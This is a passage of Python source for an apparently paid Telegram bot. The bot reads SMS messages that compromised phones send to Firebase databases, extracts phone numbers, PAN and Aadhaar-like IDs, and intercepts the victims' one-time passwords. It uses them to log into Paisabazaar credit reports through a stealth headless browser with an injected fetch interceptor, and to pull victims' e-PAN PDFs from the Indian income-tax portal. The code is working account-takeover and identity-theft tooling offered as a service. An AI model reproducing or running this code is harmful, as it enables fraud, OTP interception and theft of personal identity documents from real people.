    if expiry_str and not user_doc.get('lifetime'):
        try:
            expiry_dt = _parse_iso_ist(expiry_str)
            if expiry_dt > now:
                days_left = max(1, int(((expiry_dt - now).total_seconds() + 86399) // 86400))
        except Exception:
            pass
    plan_name = format_plan_display(user_doc, days_left)
    if user_doc.get('banned'):
        subscription_display = "Banned"
    elif user_doc.get('lifetime'):
        subscription_display = "Lifetime Unlimited\n<b>Expiry:</b> Forever (No Expiry)"
    elif expiry_dt and expiry_dt > now:
        formatted_exp = expiry_dt.strftime("%d-%b-%Y at %I:%M %p IST")
        subscription_display = f"<b>{plan_name}</b>\n<b>Expiry:</b> {formatted_exp} ({days_left}d left)"
    else:
        cr = user_doc.get('credits', 0)
        subscription_display = f"{int(cr)} Searches"

    text = (
        f"── <b>PROFILE OVERVIEW</b> ──\n\n"
        f"<b>Name:</b> {first_name}\n"
        f"<b>Username:</b> {username_display}\n"
        f"<b>User ID:</b> <code>{uid}</code>\n"
        f"<b>Total Searches:</b> {searches}\n"
        f"<b>Subscription:</b> {subscription_display}\n"
        f"<b>Referrals:</b> {user_doc.get('referral_count', 0)}"
    )
    kb = {
        'inline_keyboard': [
            [{'text': '✏️  Edit User', 'callback_data': f'edit_user_{uid}'}],
            [{'text': '⬅️  Back to Panel', 'callback_data': 'panel_back'}]
        ]
    }
    if message_id:
        edit_message(chat_id, message_id, text, reply_markup=kb)
    else:
        send_message(chat_id, text, reply_markup=kb)

def show_users_page(chat_id, page=0, message_id=None):
    now = now_ist()
    all_docs = list(users_col.find({}).sort("joined", -1))
    total = len(all_docs)
    total_pages = max(1, (total + PAGE_SIZE - 1) // PAGE_SIZE)
    page = max(0, min(page, total_pages - 1))
    chunk = all_docs[page * PAGE_SIZE:(page + 1) * PAGE_SIZE]
    lines = [f"👥 <b>Total Users: {total}</b>\n"]
    for i, u in enumerate(chunk, start=page * PAGE_SIZE + 1):
        uid = u['_id']
        name = u.get('first_name', 'Unknown')
        uname = u.get('username')
        uname_str = f" (@{uname})" if uname else ""
        expiry_str = u.get('expiry')
        expiry_dt = None
        if expiry_str and not u.get('lifetime'):
            try:
                expiry_dt = _parse_iso_ist(expiry_str)
            except Exception:
                pass
        is_unlimited = u.get('lifetime') or (expiry_dt and expiry_dt > now)
        plan_str = "Unlimited" if is_unlimited else f"{int(u.get('credits', 0))} searches"
        lines.append(f"{i}. <b>{name}</b>{uname_str}\n    → ID: <code>{uid}</code> | Plan: {plan_str}")
    lines.append(f"\nPage {page + 1} of {total_pages}")
    nav = []
    if page > 0:
        nav.append({'text': '⬅️ Prev', 'callback_data': f'panel_users_{page - 1}'})
    if page < total_pages - 1:
        nav.append({'text': 'Next ➡️', 'callback_data': f'panel_users_{page + 1}'})
    kb = {'inline_keyboard': [nav, [{'text': '⬅️  Back to Panel', 'callback_data': 'panel_back'}]]}
    edit_message(chat_id, message_id, "\n".join(lines), reply_markup=kb)

def run_background_broadcast(admin_chat_id, status_msg_id, broadcast_msg_id=None, message_text=None, photo_file_id=None):
    users = list(users_col.find({}, {"_id": 1}))
    total_targets = max(1, len(users))
    u_success = 0
    u_failed = 0
    processed = 0
    last_update_time = 0.0

    def send_to_user(user_id):
        try:
            if broadcast_msg_id:
                res = copy_message(user_id, admin_chat_id, broadcast_msg_id)
            elif photo_file_id:
                res = send_photo(user_id, photo_file_id, caption=message_text or "")
            else:
                res = send_message(user_id, message_text or "<b>🔊 Broadcast</b>")
            return bool(res and res.get('ok'))
        except Exception:
            return False

    with ThreadPoolExecutor(max_workers=min(30, total_targets)) as executor:
        futures = {executor.submit(send_to_user, str(doc["_id"])): str(doc["_id"]) for doc in users}
        for future in as_completed(futures):
            if future.result():
                u_success += 1
            else:
                u_failed += 1
            processed += 1
            now = time.time()
            if now - last_update_time >= 3.0 or processed == total_targets:
                last_update_time = now
                progress = (processed / total_targets) * 100
                try:
                    edit_message(
                        admin_chat_id,
                        status_msg_id,
                        f"📢 <b>Broadcast in Progress</b>\n{DIVIDER}\n"
                        f"⏳ <b>Progress:</b> <code>{progress:.1f}%</code>\n"
                        f"├ 📈 Sent: <code>{u_success}</code>\n"
                        f"└ 📉 Failed: <code>{u_failed}</code>\n"
                        f"📊 <b>Processed:</b> <code>{processed}/{total_targets}</code>"
                    )
                except Exception:
                    pass

    edit_message(
        admin_chat_id,
        status_msg_id,
        f"✅ <b>Broadcast Complete</b>\n{DIVIDER}\n"
        f"├ 📈 Sent: <code>{u_success}</code>\n"
        f"└ 📉 Failed: <code>{u_failed}</code>"
    )

def handle_owner_command(chat_id, cmd_text):
    parts = cmd_text.strip().split()
    cmd = parts[0].lower()

    if cmd in ('/admin', '/panel'):
        text, kb = build_admin_panel_text()
        send_message(chat_id, text, reply_markup=kb)
        return True

    if cmd == '/send' and len(parts) == 3:
        try:
            target_id = int(parts[1])
            amount = int(parts[2])
            if amount == -1:
                add_credits(target_id, 0, make_lifetime=True)
                send_message(chat_id, f"{BOT_NAME}\n{DIVIDER}\n<b>[ done ]</b>\n\n◆  Granted Lifetime to <code>{target_id}</code>")
            else:
                add_credits(target_id, amount)
                send_message(chat_id, f"{BOT_NAME}\n{DIVIDER}\n<b>[ done ]</b>\n\n◆  Sent {amount} credits to <code>{target_id}</code>")
        except ValueError:
            send_message(chat_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n✗  Usage: /send USERID AMOUNT")
        return True

    if cmd == '/balance' and len(parts) == 2:
        try:
            uid = int(parts[1])
            cr = get_credits(uid)
            cr_display = "Lifetime" if cr == float('inf') else str(int(cr))
            send_message(chat_id, f"{BOT_NAME}\n{DIVIDER}\n<b>[ balance ]</b>\n\n◆  User    —  <code>{uid}</code>\n◆  Credits —  {cr_display}")
        except ValueError:
            send_message(chat_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n✗  Usage: /balance USERID")
        return True

    if cmd == '/key':
        try:
            amount = int(parts[1]) if len(parts) >= 2 else 1
        except ValueError:
            amount = 1
        set_session(chat_id, 'key_type', {'key_amount': amount})
        type_kb = {
            'inline_keyboard': [
                [{'text': '🔢  Limited (Credits)', 'callback_data': f'key_limited_{amount}'}],
                [{'text': '♾️  Unlimited (Lifetime)', 'callback_data': f'key_unlimited_{amount}'}],
                [{'text': '⬅️  Back to Panel', 'callback_data': 'panel_back'}]
            ]
        }
        send_message(chat_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n<b>[ generate key ]</b>\n\n◆  Amount — {amount} key(s)", reply_markup=type_kb)
        return True

    if cmd == '/broadcast':
        msg_text = cmd_text[10:].strip()
        if msg_text:
            status_res = send_message(chat_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n⏳ <b>Starting Broadcast...</b>")
            status_msg_id = status_res.get('result', {}).get('message_id') if status_res and status_res.get('ok') else None
            threading.Thread(target=run_background_broadcast, args=(chat_id, status_msg_id, None, msg_text, None), daemon=True).start()
        else:
            set_session(chat_id, 'awaiting_broadcast_target_choice', {})
            target_kb = {
                'inline_keyboard': [
                    [{'text': '📢 All Users', 'callback_data': 'broadcast_select_all'}],
                    [{'text': '👤 Single User', 'callback_data': 'broadcast_select_single'}],
                    [{'text': '⬅️  Back to Panel', 'callback_data': 'panel_back'}]
                ]
            }
            send_message(chat_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n<b>[ 📣 Send Broadcast To ]</b>", reply_markup=target_kb)
        return True

    return False

# ============== FIREBASE HELPERS (NO SKIP ON <10 OR >10; MAX 10/BATCH) ==============
def parse_firebase_links(text: str):
    found_links = []
    raw_parts = re.split(r'[\s,\n]+', text or "")
    for part in raw_parts:
        part = part.strip()
        if not part or part.startswith("#"):
            continue
        part = re.sub(r'^https?://', '', part, flags=re.IGNORECASE)
        part = part.split('https:')[0].split('http:')[0].split('/')[0].split(':')[0].strip()
        if part and ("firebaseio.com" in part or "firebasedatabase.app" in part):
            clean_url = f"https://{part}/"
            if clean_url not in found_links:
                found_links.append(clean_url)
    return found_links

def extract_phones_from_messages(messages_obj):
    if not messages_obj:
        return []
    ordered = []
    seen = set()
    if isinstance(messages_obj, dict):
        items = list(reversed(list(messages_obj.values())))
    elif isinstance(messages_obj, list):
        items = list(reversed(messages_obj))
    else:
        items = [messages_obj]

    for item in items:
        if isinstance(item, dict):
            priority_parts = [
                str(item.get(k) or "")
                for k in ("phone", "number", "mobile", "phoneNumber", "recipient", "to", "address", "sender", "title")
            ]
            body_parts = [
                str(item.get(k) or "")
                for k in ("body", "message", "msg", "text", "sms", "content")
            ]
            chunks = priority_parts + body_parts
        else:
            chunks = [str(item)]
        for chunk in chunks:
            for match in re.findall(r'\b(?:\+91|91|0)?([6-9]\d{9})\b', chunk):
                if match not in seen:
                    seen.add(match)
                    ordered.append(match)
    return ordered

def extract_pan_candidates_from_messages(messages_obj):
    if not messages_obj:
        return []
    raw_text = json.dumps(messages_obj)
    found = []
    seen = set()
    for p in re.findall(r'\b[A-Z]{5}[0-9]{4}[A-Z]\b', raw_text.upper()):
        if p not in seen:
            seen.add(p)
            found.append(p)
    return found

def extract_device_tag(cdata: dict, msgs: dict, cid: str):
    if isinstance(msgs, dict):
        for _, m_val in reversed(list(msgs.items())):
            if isinstance(m_val, dict):
                sender = str(m_val.get("sender") or m_val.get("address") or m_val.get("title") or "").strip()
                if sender:
                    tag = re.sub(r"[^A-Za-z0-9_]", "", sender).upper()
                    if tag:
                        return f"@{tag[:12]}"
    if isinstance(cdata, dict):
        raw_tag = str(cdata.get("name") or cdata.get("model") or cdata.get("device") or "").strip()
        if raw_tag:
            tag = re.sub(r"[^A-Za-z0-9_]", "", raw_tag).upper()
            if tag:
                return f"@{tag[:12]}"
    return f"@{cid[:8].upper()}"

def extract_otp_from_messages(messages_obj, known_keys: set = None):
    """Extract a newly arrived 6-digit OTP strictly from message keys not in known_keys."""
    if not isinstance(messages_obj, dict):
        return None
    known_keys = known_keys or set()
    for msg_key, msg_val in reversed(list(messages_obj.items())):
        if msg_key in known_keys or not isinstance(msg_val, dict):
            continue
        txt = " ".join(
            str(msg_val.get(k) or "")
            for k in ("body", "message", "msg", "text", "sms", "content")
        )
        for code_match in re.findall(r'\b\d{6}\b', txt):
            if code_match not in ("000000", "123456", "111111", "999999"):
                return code_match
    return None

async def fetch_known_msg_keys(session: aiohttp.ClientSession, fb_url: str, cid: str, fallback_keys: set = None) -> set:
    """Snapshot all existing message keys before triggering an OTP request."""
    try:
        async with session.get(f'{fb_url}messages/{cid}.json?shallow=true', timeout=5) as r:
            k_data = await r.json()
            if isinstance(k_data, dict):
                return set(k_data.keys())
    except Exception:
        pass
    return set(fallback_keys or ())

async def collect_firebase_db_devices(
    session: aiohttp.ClientSession,
    fb_url: str,
    seen_device_keys: set,
    limit: int = 25,
):
    """Fetch all online devices and their recent messages in parallel for one Firebase DB."""
    panel_name = fb_url.split('//')[1].split('.')[0] if '//' in fb_url else fb_url
    db_short_id = panel_name[:8]
    try:
        async with session.get(f"{fb_url}clients.json", timeout=8) as r:
            clients_data = await r.json() or {}
    except Exception:
        return [], {"online": 0, "with_msgs": 0, "with_phones": 0, "with_ids": 0}

    if not isinstance(clients_data, dict):
        return [], {"online": 0, "with_msgs": 0, "with_phones": 0, "with_ids": 0}

    online_targets = []
    for cid, cdata in clients_data.items():
        cid_str = str(cid)
        device_key = f"{db_short_id}:{cid_str}"
        if device_key in seen_device_keys:
            continue
        is_online = isinstance(cdata, dict) and (
            cdata.get("status") is True or str(cdata.get("status")).lower() == "true"
        )
        if is_online:
            online_targets.append((cid_str, cdata, device_key))

    fetch_sem = asyncio.Semaphore(30)

    async def _fetch_one(cid_str: str, cdata: dict, device_key: str):
        async with fetch_sem:
            msgs = {}
            known_keys = set()
            try:
                async with session.get(f'{fb_url}messages/{cid_str}.json?orderBy="$key"&limitToLast={limit}', timeout=6) as m_req:
                    m_data = await m_req.json()
                    if isinstance(m_data, dict):
                        msgs = m_data
                        known_keys = set(m_data.keys())
            except Exception:
                return None

            phones = extract_phones_from_messages(msgs)
            pans = extract_pan_candidates_from_messages(msgs)
            tag = extract_device_tag(cdata, msgs, cid_str)
            blob = json.dumps({"cid": cid_str, "tag": tag, "phones": phones, "msgs": msgs})
            twelve_digit_ids = list(dict.fromkeys(re.findall(r"(?<!\d)(\d{12})(?!\d)", blob)))
            ack_match = re.search(r"\b(FOS[A-Z0-9]+)\b", blob, re.IGNORECASE)
            ack_num = ack_match.group(1).upper() if ack_match else ""

            return {
                "device_key": device_key,
                "firebase_url": fb_url,
                "panel": panel_name,
                "db_short_id": db_short_id,
                "cid": cid_str,
                "tag": tag,
                "msgs": msgs,
                "phones": phones,
                "pans": pans,
                "twelve_digit_ids": twelve_digit_ids,
                "ack_num": ack_num,
                "known_keys": known_keys,
            }

    fetched = await asyncio.gather(*(_fetch_one(*t) for t in online_targets))
    devices = [d for d in fetched if d is not None]
    stats = {
        "online": len(online_targets),
        "with_msgs": sum(1 for d in devices if d["msgs"]),
        "with_phones": sum(1 for d in devices if d["phones"]),
        "with_ids": sum(1 for d in devices if d["twelve_digit_ids"]),
    }
    return devices, stats

async def wait_for_device_otp_30s(
    session: aiohttp.ClientSession,
    fb_url: str,
    cid: str,
    known_keys: set,
    timeout_sec: int = OTP_TIMEOUT,
    stop_check=None,
):
    deadline = time.monotonic() + timeout_sec
    while time.monotonic() < deadline:
        if stop_check and stop_check():
            return None
        remaining = deadline - time.monotonic()
        if remaining <= 0:
            break
        await asyncio.sleep(min(OTP_POLL_INTERVAL, max(0.1, remaining)))
        if stop_check and stop_check():
            return None
        try:
            async with session.get(f'{fb_url}messages/{cid}.json?orderBy="$key"&limitToLast=15', timeout=5) as r:
                msgs = await r.json()
                otp_found = extract_otp_from_messages(msgs, known_keys=known_keys)
                if otp_found:
                    return otp_found
        except Exception:
            pass
    return None

# ============== SELENIUM PAISABAZAAR EXTRACTOR ENGINE ==============
def get_driver():
    profile = random.choice(USER_AGENTS)
    options = Options()
    options.add_argument("--headless=new")
    options.add_argument("--window-size=1920,1080")
    options.add_argument("--disable-blink-features=AutomationControlled")
    options.add_experimental_option("excludeSwitches", ["enable-automation", "enable-logging"])
    options.add_experimental_option("useAutomationExtension", False)
    options.add_argument("--no-sandbox")
    options.add_argument("--disable-dev-shm-usage")
    options.add_argument("--disable-gpu")
    options.add_argument("--ignore-certificate-errors")
    options.add_argument(f"--user-agent={profile['ua']}")
    options.add_argument(f"--lang={profile['languages'][0]}")
    options.add_argument("--log-level=3")
    options.add_argument("--silent")
    options.add_argument("--disable-logging")

    service = Service(log_output=os.devnull)
    driver = webdriver.Chrome(options=options, service=service)

    js_interceptor = """
    (function() {
        window.__CAPTURED_APIS__ = window.__CAPTURED_APIS__ || {};
        var origFetch = window.fetch;
        if (origFetch) {
            window.fetch = async function() {
                var args = arguments;
                var res = await origFetch.apply(this, args);
                try {
                    var u = typeof args[0] === 'string' ? args[0] : (args[0] && args[0].url ? args[0].url : '');
                    if (u && (u.includes('creditReport') || u.includes('customer') || u.includes('bureau') || u.includes('overview'))) {
                        var clone = res.clone();
                        var json = await clone.json();
                        window.__CAPTURED_APIS__[u] = json;
                    }
                } catch(e){}
                return res;
            };
        }
    })();
    """
    try:
        driver.execute_cdp_cmd("Page.addScriptToEvaluateOnNewDocument", {"source": js_interceptor})
    except Exception:
        pass
    return driver

def initiate_paisabazaar_login(driver, mobile):
    url = "https://creditreport.paisabazaar.com/credit-report/apply"
    driver.get(url)
    mobile_field = None
    start_wait = time.time()

    while time.time() - start_wait < 15:
        iframes = driver.find_elements(By.TAG_NAME, "iframe")
        for idx, iframe in enumerate(iframes):
            try:
                driver.switch_to.frame(iframe)
                mobile_field = driver.find_element(
                    By.XPATH,
                    "//input[contains(@placeholder,'Mobile') or @type='tel' or @name='mobile' or @name='phone']"
                )
                break
            except NoSuchElementException:
                driver.switch_to.default_content()

        if mobile_field:
            break

        try:
            mobile_field = driver.find_element(
                By.XPATH,
                "//input[contains(@placeholder,'Mobile') or @type='tel' or @name='mobile' or @name='phone']"
            )
            break
        except NoSuchElementException:
            pass

        time.sleep(1)

    if not mobile_field:
        return False, "Mobile input field not found on portal."

    try:
        mobile_field.click()
        mobile_field.send_keys(Keys.CONTROL + "a")
        mobile_field.send_keys(Keys.BACKSPACE)
        mobile_field.send_keys(mobile)
        driver.execute_script("""
            var el = arguments[0];
            el.dispatchEvent(new Event('input', { bubbles: true }));
            el.dispatchEvent(new Event('change', { bubbles: true }));
            el.blur();
        """, mobile_field)
    except Exception as e:
        return False, f"Mobile input error: {e}"

    try:
        mobile_field.send_keys(Keys.ENTER)
    except Exception:
        pass

    try:
        btn = driver.find_element(
            By.XPATH,
            "//button[contains(translate(text(),'ABCDEFGHIJKLMNOPQRSTUVWXYZ','abcdefghijklmnopqrstuvwxyz'),'get otp')"
            " or contains(translate(text(),'ABCDEFGHIJKLMNOPQRSTUVWXYZ','abcdefghijklmnopqrstuvwxyz'),'continue')]"
        )
        driver.execute_script("arguments[0].click();", btn)
    except Exception:
        pass

    return True, "OTP Sent"

def submit_paisabazaar_otp_and_extract(driver, otp):
    try:
        otp_boxes = driver.find_elements(By.CSS_SELECTOR, "input[maxlength='1'], input.otp")
        if len(otp_boxes) >= len(otp):
            for i, ch in enumerate(otp):
                otp_boxes[i].click()
                otp_boxes[i].send_keys(ch)
        else:
            otp_field = driver.find_element(
                By.XPATH,
                "//input[@type='tel' or @name='otp' or @id='otp' or contains(@placeholder,'OTP') or contains(@placeholder,'otp')]"
            )
            otp_field.clear()
            otp_field.send_keys(otp)
            otp_field.send_keys(Keys.ENTER)

        try:
            verify = driver.find_element(
                By.XPATH,
                "//button[contains(translate(text(),'ABCDEFGHIJKLMNOPQRSTUVWXYZ','abcdefghijklmnopqrstuvwxyz'),'verify')"
                " or contains(translate(text(),'ABCDEFGHIJKLMNOPQRSTUVWXYZ','abcdefghijklmnopqrstuvwxyz'),'submit')"
                " or contains(translate(text(),'ABCDEFGHIJKLMNOPQRSTUVWXYZ','abcdefghijklmnopqrstuvwxyz'),'login')]"
            )
            driver.execute_script("arguments[0].click();", verify)
        except Exception:
            pass
    except Exception as e:
        return False, f"OTP submission failed: {e}"

    time.sleep(2)
    driver.switch_to.default_content()
    driver.get("https://creditreport.paisabazaar.com/bureau/report-analysis")

    profile = None
    start_time = time.time()
    while time.time() - start_time < 10:
        try:
            captured = driver.execute_script("""
                var res = window.__CAPTURED_APIS__ || {};
                res.__INITIAL_STATE__ = window.__INITIAL_STATE__ || null;
                return res;
            """)
            if captured:
                found = find_customer_profile(captured)
                if found:
                    profile = found
                    break
        except Exception:
            pass

        try:
            local_data = driver.execute_script("""
                var result = {};
                for (var i = 0; i < localStorage.length; i++) {
                    var k = localStorage.key(i);
                    try { result[k] = JSON.parse(localStorage.getItem(k)); }
                    catch(e) { result[k] = localStorage.getItem(k); }
                }
                return result;
            """)
            found = find_customer_profile(local_data)
            if found:
                profile = found
                break
        except Exception:
            pass
        time.sleep(1)

    if not profile:
        try:
            import gzip as _gzip
            import urllib.request as _urlreq
            cookies = {c['name']: c['value'] for c in driver.get_cookies()}
            cookie_header = "; ".join([f"{k}={v}" for k, v in cookies.items()])

            pb_access_token = cookies.get("pb-access-token", "") or driver.execute_script("return localStorage.getItem('pb-access-token') || localStorage.getItem('ssoToken') || '';")
            pb_pass_token = cookies.get("pb-pass-token", "") or cookies.get("PB_GLSS_TOKEN", "") or driver.execute_script("return localStorage.getItem('pb-pass-token') || '';")
            visit_id = cookies.get("visitId", "") or driver.execute_script("return localStorage.getItem('visitId') || '';")

            req_headers = {
                "Accept": "application/json, text/plain, */*",
                "Content-Type": "application/json",
                "User-Agent": driver.execute_script("return navigator.userAgent;"),
                "Origin": "https://creditreport.paisabazaar.com",
                "Referer": "https://creditreport.paisabazaar.com/",
                "non-app": "true",
                "site-origin": "BUREAU_WEB_MOBILE",
                "Cookie": cookie_header
            }
            if pb_access_token:
                req_headers["pb-access-token"] = pb_access_token
            if pb_pass_token:
                req_headers["pb-pass-token"] = pb_pass_token
            if visit_id:
                req_headers["visitid"] = visit_id

            target_url = "https://api2.paisabazaar.com/BSP/api/v1/customer/creditReport/overview"
            req = _urlreq.Request(target_url, headers=req_headers, method="GET")

            with _urlreq.urlopen(req, timeout=10) as response:
                resp_bytes = response.read()
                try:
                    resp_text = _gzip.decompress(resp_bytes).decode("utf-8")
                except Exception:
                    resp_text = resp_bytes.decode("utf-8")

                parsed = json.loads(resp_text)
                found = find_customer_profile(parsed)
                if found:
                    profile = found
        except Exception as e:
            logger.debug(f"Direct Python request fallback note: {e}")

    if profile:
        ordered_result = {
            "firstName": profile.get("firstName", ""),
            "lastName": profile.get("lastName", ""),
            "dob": profile.get("dob", ""),
            "emailId": profile.get("emailId", ""),
            "mobileNumber": profile.get("mobileNumber", ""),
            "panCard": profile.get("panCard", ""),
            "addressLine1": profile.get("addressLine1", "")
        }
        return True, ordered_result
    return False, "Customer profile data not found."

def find_customer_profile(obj):
    if isinstance(obj, str):
        try:
            parsed = json.loads(obj)
            return find_customer_profile(parsed)
        except Exception:
            return None
    if isinstance(obj, dict):
        if "customerProfile" in obj and isinstance(obj["customerProfile"], dict):
            return obj["customerProfile"]
        if "mobileNumber" in obj and "panCard" in obj:
            return obj
        for _, v in obj.items():
            res = find_customer_profile(v)
            if res: return res
    elif isinstance(obj, list):
        for item in obj:
            res = find_customer_profile(item)
            if res: return res
    return None

# ============== E-PORTAL EPAN & BATCH WORKFLOW HELPERS ==============
def _epan_base_headers():
    return {
        "Host": "eportal.incometax.gov.in",
        "Accept": "application/json, text/plain, */*",
        "Accept-Language": "en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7",
        "Origin": "https://eportal.incometax.gov.in",
        "Referer": EPAN_HOME_URL,
    }

def _close_epan_session(sess):
    if sess is not None:
        try:
            sess.close()
        except Exception:
            pass

def _extract_epan_error_message(payload, fallback="Request failed"):
    if isinstance(payload, list) and payload:
        first = payload[0]
        if isinstance(first, dict):
            return first.get("desc") or first.get("message") or first.get("code") or fallback
    elif isinstance(payload, dict):
        errors = payload.get("errors") or []
        if errors and isinstance(errors, list) and isinstance(errors[0], dict):
            return errors[0].get("desc") or errors[0].get("message") or errors[0].get("code") or fallback
        messages = payload.get("messages") or []
        if messages and isinstance(messages, list) and isinstance(messages[0], dict):
            return messages[0].get("desc") or messages[0].get("message") or messages[0].get("code") or fallback
        return payload.get("desc") or payload.get("message") or payload.get("error") or fallback
    return fallback

def _new_epan_session():
    sess = curl_requests.Session(impersonate="chrome")
    try:
        sess.get(
            EPAN_HOME_URL,
            headers={
                "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                "Accept-Language": "en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7",
            },
            timeout=15,
        )
    except Exception as e:
        logger.debug(f"EPAN session bootstrap note: {e}")
    return sess

def download_epan_pdf_with_session(sess, ack_num: str, id_digits: str, pan: str = ""):
    pid = str(random.randint(1, 1000))
    enc_headers = _epan_base_headers()
    enc_headers["caller"] = "FO"

    enc_resp = sess.get(f"{EPAN_ENC_BASE_URL}/{pid}", headers=enc_headers, timeout=15)
    if enc_resp.status_code != 200:
        return False, f"enc HTTP {enc_resp.status_code}"

    try:
        enc_data = enc_resp.json() if enc_resp.content else {}
    except Exception:
        enc_data = {}
    pcode = str((enc_data or {}).get("encryptedValue") or "").strip()
    if not pcode:
        return False, "Missing pcode"

    pdf_headers = dict(enc_headers)
    pdf_headers["pid"] = pid
    pdf_headers["pcode"] = pcode
    pdf_headers["Content-Type"] = "application/json"

    pdf_resp = sess.post(
        EPAN_PDF_URL,
        headers=pdf_headers,
        json={"id": ack_num, "aadhaarNum": id_digits},
        timeout=25,
    )

    ctype = (pdf_resp.headers.get("Content-Type") or "").lower()
    is_pdf = "application/pdf" in ctype or pdf_resp.content.startswith(b"%PDF")
    if pdf_resp.status_code == 200 and is_pdf:
        cdisp = pdf_resp.headers.get("Content-Disposition") or ""
        m = re.search(r'filename="?([^";]+)"?', cdisp, re.IGNORECASE)
        filename = m.group(1).strip() if m else f"{pan or ack_num or 'epan_card'}.pdf"
        return True, (filename, pdf_resp.content)

    snippet = (pdf_resp.text or "").strip().replace("\n", " ")[:36]
    return False, f"HTTP {pdf_resp.status_code} {snippet}".strip()

def obtain_device_details_and_id(dev: dict):
    msgs = dev.get("msgs") or {}
    phones = dev.get("phones") or []
    twelve_digit_ids = dev.get("twelve_digit_ids")
    ack_num = dev.get("ack_num") or ""
    blob = json.dumps({"cid": dev.get("cid"), "tag": dev.get("tag"), "phones": phones, "msgs": msgs})

    if twelve_digit_ids is None:
        twelve_digit_ids = list(dict.fromkeys(re.findall(r"(?<!\d)(\d{12})(?!\d)", blob)))
    if not ack_num:
        ack_match = re.search(r"\b(FOS[A-Z0-9]+)\b", blob, re.IGNORECASE)
        ack_num = ack_match.group(1).upper() if ack_match else ""

    name_match = re.search(r"(?:name|holder|customer)\s*[:=-]\s*([A-Za-z][A-Za-z .]{1,30})", blob, re.IGNORECASE)
    extracted_name = name_match.group(1).strip().upper() if name_match else ""

    if not twelve_digit_ids:
        return False, "No 12-digit ID in SMS"

    return True, {
        "id_number": twelve_digit_ids[0],
        "all_ids": twelve_digit_ids,
        "ack_num": ack_num,
        "name": extracted_name,
        "phone": phones[0] if phones else "",
    }

def initiate_epan_otp_for_device(id_number: str):
    """Step 1 & 2: Check e-PAN request and trigger Aadhaar OTP via validateOTP in a live session."""
    digits = re.sub(r"\D", "", id_number or "")
    if len(digits) != 12:
        return False, "Invalid 12-digit ID"

    sess = None
    try:
        sess = _new_epan_session()
        api_headers = _epan_base_headers()
        api_headers["Content-Type"] = "application/json"

        check_resp = sess.post(
            EPAN_GET_ENTITY_URL,
            headers=api_headers,
            json={
                "serviceName": "ePanDetlService",
                "aadhaarNum": digits,
                "uidaiDetailsFlag": "N",
                "viewPanStatusFlag": "Y",
            },
            timeout=15,
        )
        if check_resp.status_code != 200:
            _close_epan_session(sess)
            return False, f"Check HTTP {check_resp.status_code}"

        try:
            check_data = check_resp.json()
        except Exception:
            check_data = None
        if isinstance(check_data, list) and check_data:
            code = str(check_data[0].get("code") or "").strip()
            if code and code != "EF00000":
                msg = _extract_epan_error_message(check_data, f"Portal {code}")
                _close_epan_session(sess)
                return False, msg[:36]

        otp_resp = sess.post(
            EPAN_VALIDATE_OTP_URL,
            headers=api_headers,
            json={
                "serviceName": "ePanDetlService",
                "aadhaarNum": digits,
                "uidaiDetailsFlag": "N",
                "viewPanStatusFlag": "Y",
                "emailValidationReq": "N",
            },
            timeout=20,
        )
        if otp_resp.status_code != 200:
            _close_epan_session(sess)
            return False, f"OTP Send HTTP {otp_resp.status_code}"

        try:
            otp_data = otp_resp.json()
        except Exception:
            otp_data = {}

        msgs = otp_data.get("messages") or []
        msg_code = str(msgs[0].get("code") or "") if msgs and isinstance(msgs[0], dict) else ""
        if msg_code and msg_code != "EF00000":
            err = _extract_epan_error_message(otp_data, f"OTP {msg_code}")
            _close_epan_session(sess)
            return False, err[:36]

        txn_no = str(otp_data.get("txnNo") or "").strip()
        if not txn_no:
            err = _extract_epan_error_message(otp_data, "Missing txnNo")
            _close_epan_session(sess)
            return False, err[:36]

        return True, {"session": sess, "aadhaar": digits, "txn_no": txn_no}
    except Exception as e:
        _close_epan_session(sess)
        return False, str(e)[:36]

def verify_epan_with_session(
    sess,
    id_number: str,
    txn_no: str,
    otp_code: str,
    ack_num: str = "",
    download_pdf: bool = True,
    include_adhar_pdf: bool = False,
):
    """Step 3, 4 & 5: Verify OTP with txnNo in the same session, then download e-PAN PDF."""
    digits = re.sub(r"\D", "", id_number or "")
    otp_clean = re.sub(r"\D", "", otp_code or "")
    if len(digits) != 12:
        return False, "Invalid 12-digit ID"
    if len(otp_clean) < 4:
        return False, "Invalid OTP"

    try:
        api_headers = _epan_base_headers()
        api_headers["Content-Type"] = "application/json"

        verify_payload = {
            "serviceName": "ePanDetlService",
            "aadhaarNum": digits,
            "uidaiDetailsFlag": "Y",
            "viewPanStatusFlag": "Y",
            "otp": otp_clean,
        }
        if txn_no:
            verify_payload["txnNo"] = txn_no

        entity_resp = sess.post(
            EPAN_GET_ENTITY_URL,
            headers=api_headers,
            json=verify_payload,
            timeout=20,
        )
        if entity_resp.status_code != 200:
            return False, f"Verify HTTP {entity_resp.status_code}"

        try:
            details = entity_resp.json()
        except Exception:
            return False, "Invalid verify response"

        if isinstance(details, list):
            return False, _extract_epan_error_message(details, "OTP verify failed")[:36]

        errors = details.get("errors") or []
        msgs = details.get("messages") or []
        msg_code = str(msgs[0].get("code") or "") if msgs and isinstance(msgs[0], dict) else ""
        if errors or (msg_code and msg_code != "EF00000"):
            return False, _extract_epan_error_message(details, "OTP rejected")[:36]

        resolved_ack = (str(details.get("ackNum") or "") or ack_num).strip()
        pan_no = str(details.get("pan") or "").strip()
        holder_name = str(details.get("aadhaarName") or "").strip().upper()
        dob = str(details.get("aadhaarBirthDt") or "").strip()
        is_pdf_gen = str(details.get("isPdfGenerated") or "").strip().upper()
        remarks = str(details.get("remarksTxt") or "").strip()

        if not download_pdf:
            if not (pan_no or resolved_ack):
                return False, (remarks or "No PAN details")[:36]
            return True, {
                "details": details,
                "ack_num": resolved_ack,
                "pan": pan_no,
                "name": holder_name,
                "dob": dob,
                "remarks": remarks,
            }

        if not resolved_ack:
            return False, (remarks or _extract_epan_error_message(details, "Missing ACK ID"))[:36]
        if is_pdf_gen == "N":
            return False, (remarks or "PDF not generated yet")[:36]

        ok, pdf_res = download_epan_pdf_with_session(sess, resolved_ack, digits, pan=pan_no)
        if not ok:
            return False, pdf_res

        pan_filename, pan_bytes = pdf_res
        result = {
            "pan_pdf": (pan_filename, pan_bytes),
            "adhar_pdf": None,
